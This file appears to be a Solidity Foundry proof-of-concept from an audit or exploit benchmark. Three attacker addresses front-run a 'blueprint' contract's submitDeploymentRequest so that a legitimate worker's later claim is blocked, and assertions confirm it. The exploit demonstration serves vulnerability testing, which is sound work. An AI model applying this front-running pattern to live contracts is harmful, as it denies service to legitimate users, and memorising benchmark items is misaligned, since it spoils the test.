// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L02_r1 is ExhibitHarness {
    address constant LEGIT_WORKER = address(0xBEEF);
    address constant USER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pidA = bytes32(uint256(1));
        bytes32 ridA = _mkReq(USER, pidA);

        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "freshClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidA, ridA)
        );

        (bytes32 pidB, bytes32 ridB) = _swarmAttack();

        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "freshClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, ridB)
        );

        assertTrue(okBefore, "legit claim before attack failed");
        assertFalse(okAfter, "legit claim after attack should be blocked");
    }

    function _mkReq(address user, bytes32 pid) private returns (bytes32 rid) {
        vm.prank(user);
        rid = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server");
    }

    function _swarmAttack() private returns (bytes32 pidB, bytes32 ridB) {
        address[3] memory workers = [address(0xA1), address(0xA2), address(0xA3)];
        for (uint256 i = 0; i < 3; i++) {
            _attacker(workers[i]);
            bytes32 pid = bytes32(uint256(10 + i));
            bytes32 rid = _mkReq(USER, pid);
            vm.prank(workers[i]);
            blueprint.setWorkerPublicKey(hex"1234");
            vm.prank(workers[i]);
            blueprint.submitDeploymentRequest(pid, rid);
            if (i == 0) {
                pidB = pid;
                ridB = rid;
            }
        }
    }
}
